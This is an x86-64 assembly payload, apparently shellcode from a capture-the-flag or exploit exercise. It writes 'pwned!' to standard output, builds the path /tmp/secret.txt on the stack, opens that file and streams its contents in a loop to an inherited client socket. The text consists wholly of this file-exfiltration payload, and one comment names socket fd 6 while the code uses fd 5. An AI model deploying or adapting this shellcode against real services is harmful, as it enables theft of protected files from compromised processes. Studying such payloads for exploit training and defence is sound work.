	.text
	.global _start
_start:
	# 1. write "pwned!\n" to stdout (variant 1)
	subq	$8, %rsp
	movl	$0x656e7770, (%rsp)
	movw	$0x2164, 4(%rsp)
	movb	$9, 6(%rsp)
	incb	6(%rsp)				# 0x21 + ... -> '\n' at runtime
	movl	$1, %eax
	movl	$1, %edi
	movq	%rsp, %rsi
	movl	$7, %edx
	syscall

	# 2. build "/tmp/secret.txt\0" on the stack
	movabsq	$0x007478742e746572, %rcx	# "ret.txt\0" (higher address)
	pushq	%rcx
	movabsq	$0x6365732f706d742f, %rcx	# "/tmp/sec" (lower address)
	pushq	%rcx
	# now (%rsp) points to "/tmp/secret.txt\0"

	# 3. fd = open(path, O_RDONLY)
	movq	%rsp, %rdi
	xorl	%esi, %esi
	movl	$2, %eax			# SYS_open
	syscall
	movq	%rax, %rbx			# rbx = file fd

	# 4. loop: read chunk from file, write it to client socket (fd 6)
loop:
	xorl	%eax, %eax			# SYS_read
	movq	%rbx, %rdi
	leaq	0x200(%rsp), %rsi		# buffer far above the code
	movl	$0x100, %edx
	syscall
	testq	%rax, %rax
	jle	done				# 0 = EOF, <0 = error
	movq	%rax, %rdx
	movl	$1, %eax			# SYS_write
	movl	$5, %edi			# client socket
	leaq	0x200(%rsp), %rsi
	syscall
	jmp	loop

done:
	movl	$60, %eax			# SYS_exit
	xorl	%edi, %edi
	syscall

